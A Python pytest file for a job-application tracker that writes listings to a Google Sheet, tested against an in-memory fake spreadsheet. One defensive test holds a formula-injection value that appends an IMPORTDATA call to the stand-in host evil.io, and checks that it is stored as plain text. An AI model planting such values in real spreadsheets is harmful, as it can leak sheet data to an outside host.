import re

import pytest

from jobagent.config import CANDIDATE
from jobagent.google_api import Google
from jobagent.sheet import COLUMNS, JobSheet
from jobagent.store import Store

CFG = {"google": {"sheet_id": "S", "sheet_tab": "Sheet1", "old_tracker_id": "OLD", "drive_folder_id": "F", "old_tracker_tab": "Processed Log"},
       "candidate": CANDIDATE | {"home_city": "Berlin"}}


class FakeGoogle:
    """An in-memory spreadsheet with the same read/write methods."""
    def __init__(self):
        self.data = {"Sheet1": []}

    def read(self, _id, tab, cells="A:Z", formulas=False):
        show = lambda v: v if formulas else str(v).upper() if isinstance(v, bool) else re.sub(r'^=HYPERLINK\(".*?","(.*?)"\)$', r"\1", str(v))
        rows = [[show(v) for v in r] for r in self.data[tab]]
        while rows and not any(v != "" for v in rows[-1]):
            rows.pop()
        return rows[:1] if cells == "1:1" else rows

    def write(self, _id, updates, formulas=False):
        for rng, values in updates:
            tab, col, row = re.match(r"'(.+)'!([A-Z])(\d+)", rng).groups()
            grid, r, c = self.data[tab], int(row) - 1, ord(col) - 65
            while len(grid) <= r:
                grid.append([])
            grid[r] += [""] * (c + len(values[0]) - len(grid[r]))
            grid[r][c:c + len(values[0])] = [v if isinstance(v, bool) else str(v) for v in values[0]]

    def tabs(self, _id):
        return [{"properties": {"title": t, "sheetId": i}} for i, t in enumerate(self.data)]

    def batch(self, _id, req):
        self.batches = getattr(self, "batches", 0) + 1
        grid = lambda area: self.data[list(self.data)[area["sheetId"]]]
        for r in req:
            (kind, v), = r.items()
            if kind == "addSheet":
                self.data[v["properties"]["title"]] = []
            elif kind in ("insertDimension", "deleteDimension"):
                at, columns, new = v["range"], v["range"]["dimension"] == "COLUMNS", kind == "insertDimension"
                for line in grid(at) if columns else [grid(at)]:
                    line[at["startIndex"]:at["startIndex"] if new else at["endIndex"]] = ["" if columns else []] if new else []
            elif kind == "copyPaste":
                a, b = v["source"], v["destination"]
                grid(b)[b["startRowIndex"]] = list(grid(a)[a["startRowIndex"]])
            elif kind == "updateCells":
                row = grid(v["start"])[v["start"]["rowIndex"]]
                row += [""] * (len(COLUMNS) - len(row))
                row[v["start"]["columnIndex"]] = next(iter(v["rows"][0]["values"][0].get("userEnteredValue", {"": ""}).values()))

    def addresses(self, _id, tab, column="A"):
        n = ord(column) - 65
        return [r[n] if len(r) > n else "" for r in self.data[tab]]

    def edit(self, row, col, value, tab="Sheet1"):
        self.data[tab][row - 1][COLUMNS.index(col)] = value

    def cell(self, row, col, tab="Sheet1"):
        return self.data[tab][row - 1][COLUMNS.index(col)]


@pytest.fixture
def sheet(tmp_path):
    g = FakeGoogle()
    s = JobSheet(g, CFG, Store(tmp_path / "t.db"))
    s.prepare()
    return g, s


def test_headers_written_once(sheet):
    g, s = sheet
    s.prepare()
    assert g.data["Sheet1"] == [COLUMNS]


def test_rerun_adds_no_duplicates(sheet):
    g, s = sheet
    row = {"Job Role": "Analyst, Acme", "Status": "New", "Match Score": 80}
    assert s.upsert("a1", row) == "added"
    assert s.upsert("a1", row) == "unchanged"
    assert s.upsert("b2", row) == "added"
    assert len(g.data["Sheet1"]) == 3


def test_app_updates_its_own_values(sheet):
    g, s = sheet
    s.upsert("a1", {"Status": "New"})
    assert s.upsert("a1", {"Status": "Ready to Apply", "New Resume Link": "http://x"}) == "updated"
    assert g.cell(2, "Status") == "Ready to Apply" and g.cell(2, "New Resume Link") == '=HYPERLINK("http://x","CV")'
    assert s.rows()["a1"][1]["New Resume Link"] == "http://x"
    assert s.upsert("a1", {"New Resume Link": "http://x"}) == "unchanged"


def test_your_edits_win(sheet):
    g, s = sheet
    s.upsert("a1", {"Status": "New", "Products Supported": "Not stated"})
    g.edit(2, "Status", "Applied")
    g.edit(2, "Products Supported", "Search ads")
    g.edit(2, "Notes", "Called them")
    s.upsert("a1", {"Status": "Ready to Apply", "Products Supported": "Other", "Notes": "app text", "Match Score": 75})
    assert [g.cell(2, c) for c in ("Status", "Products Supported", "Notes", "Match Score")] == ["Applied", "Search ads", "Called them", "75"]


def test_sorting_the_sheet_does_not_confuse_rows(sheet):
    g, s = sheet
    s.upsert("a1", {"Status": "New"})
    s.upsert("b2", {"Status": "New"})
    g.data["Sheet1"][1], g.data["Sheet1"][2] = g.data["Sheet1"][2], g.data["Sheet1"][1]
    s.upsert("a1", {"Status": "Needs Review"})
    assert g.cell(3, "Status") == "Needs Review" and g.cell(2, "Status") == "New"


def test_deleted_rows_stay_deleted(sheet):
    g, s = sheet
    s.upsert("a1", {"Status": "New"})
    del g.data["Sheet1"][1]
    assert s.upsert("a1", {"Status": "New"}) == "moved or deleted by you"


def test_foreign_header_is_never_overwritten(sheet):
    g, s = sheet
    g.data["Sheet1"] = [["Something", "else"]]
    with pytest.raises(ValueError):
        s.prepare()


def test_old_tracker_is_read_only():
    g = Google.__new__(Google)
    g.cfg = CFG["google"]
    for call in (lambda: g.write("OLD", [("A1", [["x"]])]), lambda: g.batch("OLD", [])):
        with pytest.raises(PermissionError):
            call()


def test_client_file_must_be_a_desktop_client(tmp_path):
    from jobagent.google_api import SetupNeeded, client_file
    (tmp_path / "n8n.json").write_text('{"web": {}}')
    with pytest.raises(SetupNeeded, match="Desktop app"):
        client_file(tmp_path)
    (tmp_path / "client_secret_new.json").write_text('{"installed": {}}')
    assert client_file(tmp_path).name == "client_secret_new.json"


def test_access_problem_names_the_api_and_project():
    from jobagent.google_api import access_problem
    text = access_problem("Google Sheets API has not been used in project 885 before or it is disabled.")
    assert "Sheets API is switched off" in text and text.endswith("sheets.googleapis.com?project=885")
    assert "file picker" in access_problem("<HttpError 404 File not found>")


def test_an_address_cannot_smuggle_in_a_formula(sheet):
    g, s = sheet
    bad = 'https://x.io/","a")&IMPORTDATA("https://evil.io'
    s.upsert("a1", {"Status": "New", "Job Link": bad})
    assert g.cell(2, "Job Link") == bad                      # stored as plain text (RAW), not as a formula


def test_design_is_applied_once_and_shortens_old_links(sheet):
    g, s = sheet
    s.upsert("a1", {"Job Link": "https://a.io/1", "Status": "New"})
    s.upsert("b2", {"Job Link": "https://a.io/2", "Status": "New"})
    g.edit(2, "Job Link", "https://a.io/1")                  # as an older version wrote it
    g.edit(3, "Job Link", "https://mine.io")                 # changed by you
    s.store.put("sheet_design", {"version": 2, "rules": 13})      # as the version before the new tabs stored it
    s.prepare()
    assert g.cell(2, "Job Link") == '=HYPERLINK("https://a.io/1","Open job")' and g.cell(3, "Job Link") == "https://mine.io"
    assert s.upsert("b2", {"Job Link": "https://a.io/2"}) == "unchanged"
    before = g.batches
    s.design()
    assert g.batches == before


def test_design_covers_every_column():
    from jobagent import sheet_design
    from jobagent.sheet import RUNS
    assert set(sheet_design.WIDTH) == set(COLUMNS) and len(sheet_design.RUN_WIDTH) == len(RUNS)
    assert len(sheet_design.ADD_WIDTH) == len(__import__("jobagent.sheet", fromlist=["x"]).ADD_COLUMNS)
    assert len(sheet_design.COMPANY_WIDTH) == len(__import__("jobagent.sheet", fromlist=["x"]).COMPANY_COLUMNS)
    assert set(sheet_design.STATUS) == set(__import__("jobagent.sheet", fromlist=["STATUSES"]).STATUSES)


def test_readable_gaps_and_pay():
    from jobagent.filters import salary_max_eur
    from jobagent.sheet import gap_lines
    from jobagent.sources.boards import pay_text
    assert gap_lines(["No Git. The post asks for it.", "5+ years, e.g. in B2B"]) == "• No Git\n• 5+ years, e.g. in B2B" and gap_lines([]) == "None found"
    text = pay_text({"min": 70000, "max": 85000, "currency": "EUR", "period": "YEARLY"}, "period")
    assert text == "70,000 - 85,000 EUR per year" and salary_max_eur(text) == 85000


# Moving rows between the tabs ------------------------------------------------
def names(g, tab):
    return [r[COLUMNS.index("Job Role")] for r in g.data[tab][1:]]


@pytest.fixture
def three(sheet):
    g, s = sheet
    for i in "abc":
        s.upsert(i, {"Job Role": i, "Status": "New", "Match Score": 80, "Job Link": f"https://x.io/{i}", "Gaps": "None found"})
    return g, s


def test_ticking_done_moves_the_whole_row_and_unticking_brings_it_back(three):
    g, s = three
    g.edit(3, "Notes", "Called them")
    g.edit(3, "Done", True)
    before = dict(zip(COLUMNS, g.data["Sheet1"][2]))
    assert s.tidy(wait=0) == 1 and s.tidy(wait=0) == 0
    assert names(g, "Sheet1") == ["a", "c"] and names(g, "Applied") == ["b"]
    after = dict(zip(COLUMNS, g.data["Applied"][1]))
    assert after["Status"] == "Applied" and after["Applied Date"] > 46000 and after["Done"] is True
    changed = {"Status", "Applied Date"}
    assert {k: v for k, v in after.items() if k not in changed} == {k: v for k, v in before.items() if k not in changed}
    assert s.upsert("b", {"Status": "Ready to Apply"}) == "moved or deleted by you"      # a later search does not add it again
    g.edit(2, "Done", False, "Applied")
    assert s.tidy(wait=0) == 1
    assert names(g, "Sheet1") == ["b", "a", "c"] and names(g, "Applied") == []
    assert (g.cell(2, "Status"), g.cell(2, "Applied Date"), g.cell(2, "Notes"), g.cell(2, "Done")) == ("New", "", "Called them", False)


def test_many_moves_at_once_never_mix_up_rows(three):
    g, s = three
    g.edit(2, "Done", True)
    g.edit(3, "Status", "Skipped")
    g.edit(4, "Status", "Interview")
    s.tidy(wait=0)
    assert (names(g, "Sheet1"), names(g, "Applied"), names(g, "Skipped")) == ([], ["a", "c"], ["b"])
    assert g.cell(3, "Status", "Applied") == "Interview" and g.cell(2, "Done", "Skipped") is False
    s.upsert("d", {"Job Role": "d", "Status": "New"})
    g.edit(2, "Done", True)                                  # d leaves the main tab while c returns and b goes to Applied
    g.edit(3, "Status", "New", "Applied")
    g.edit(2, "Done", True, "Skipped")
    s.tidy(wait=0)
    assert (names(g, "Sheet1"), sorted(names(g, "Applied")), names(g, "Skipped")) == (["c"], ["a", "b", "d"], [])


def test_rows_you_type_into_applied_yourself_stay_there(three):
    g, s = three
    g.data["Applied"].append(["", "Analyst at Zeta"] + [""] * (len(COLUMNS) - 2))
    assert s.tidy(wait=0) == 0


def test_a_row_moving_while_the_app_writes_does_not_damage_its_neighbour(three):
    g, s = three
    real, state = g.write, {"moved": False}

    def write(_id, updates, formulas=False):
        if updates and not state["moved"]:
            state["moved"] = True
            del g.data["Sheet1"][1]                          # the Google script moves row a away just before the write
        real(_id, updates, formulas)
    g.write = write
    s.upsert("b", {"Match Score": 91, "Gaps": "• dbt"})
    assert [[r[COLUMNS.index(c)] for c in ("Job Role", "Match Score", "Gaps")] for r in g.data["Sheet1"][1:]] == [["b", "91", "• dbt"], ["c", "80", "None found"]]


def test_an_older_sheet_gets_the_done_column_and_keeps_its_rows(tmp_path):
    g = FakeGoogle()
    g.data = {"Sheet1": [COLUMNS[1:], ["Analyst"] + [""] * 12 + ["a1", "", "mine", ""]], "Runs": [["Started"]]}
    s = JobSheet(g, CFG, Store(tmp_path / "t.db"))
    s.prepare()
    assert g.data["Sheet1"][0] == COLUMNS and s.rows()["a1"][1]["Notes"] == "mine" and set(g.data) == {"Sheet1", "Runs", "Add Links", "Companies", "Applied", "Skipped"}


def test_text_pasted_over_many_rows_is_joined_again(sheet):
    g, s = sheet
    g.data["Add Links"] += [["https://linkedin.com/jobs/view/1", "About the job", ""], ["", "You use SQL", ""], ["", "", ""], ["", "Berlin", ""], ["https://x.io/2", "", "Already in your list"]]
    assert [(e.link[-1], e.text) for e in s.new_links()] == [("1", "About the job\nYou use SQL\nBerlin")]


def test_the_google_script_follows_the_same_rules(tmp_path):
    """Runs google_script/Code.gs in Node with a small stand-in for Google's spreadsheet objects."""
    import json
    import shutil
    import subprocess
    from pathlib import Path

    from jobagent.sheet import APPLIED, SENT, SKIPPED, STATUSES, destination
    if not shutil.which("node"):
        pytest.skip("Node is not installed")
    root = Path(__file__).parent
    r = subprocess.run(["node", str(root / "script_test.js"), str(root.parent / "google_script/Code.gs")], input=json.dumps(COLUMNS), capture_output=True, text=True)
    assert r.returncode == 0, r.stderr
    for tab, done, status, to in json.loads(r.stdout):
        mine = destination("" if tab == "Sheet1" else tab, done, status)
        assert (mine if mine != "" else "Sheet1") == to, (tab, done, status)
